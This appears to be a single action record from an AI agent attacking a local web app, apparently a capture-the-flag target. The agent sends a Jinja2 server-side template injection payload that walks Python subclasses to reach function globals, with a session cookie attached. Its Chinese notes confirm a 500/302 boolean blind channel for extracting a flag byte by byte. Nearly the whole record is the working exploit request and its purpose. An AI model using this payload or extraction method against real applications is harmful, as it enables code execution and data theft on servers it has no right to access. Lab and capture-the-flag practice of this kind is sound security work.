# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若返回302则确认false分支不触发异常，500/302布尔盲注原语成立","directly_call_identifier":"test_jinja2_conditional_500_false_branch","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","https":"auto","method":"POST","post-params":"name={% if ''.__class__.__mro__[1].__subclasses__() %}{{''.__class__.__mro__[1].__subclasses__()[9999].__init__.__globals__}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"evidence":"## 500/302条件盲注原语验证\n主体: POST /profile name字段\n动作: 发送Jinja2条件表达式 `{% if ''.__class__.__mro__[1].__subclasses__() %}{{...[0].__init__.__globals__}}{% endif %}`\n观测: true分支(访问globals)触发HTTP 500，false分支(空条件或越界索引)返回HTTP 302\n控制含义: 已建立稳定的500/302布尔盲注通道，true=500/false=302可作为逐字节提取flag的反馈原语","identifier":"test_jinja2_conditional_500_false_branch","next_movements":[{"id":"ssti_blind_exploit_via_500","op":"done"}]}
```

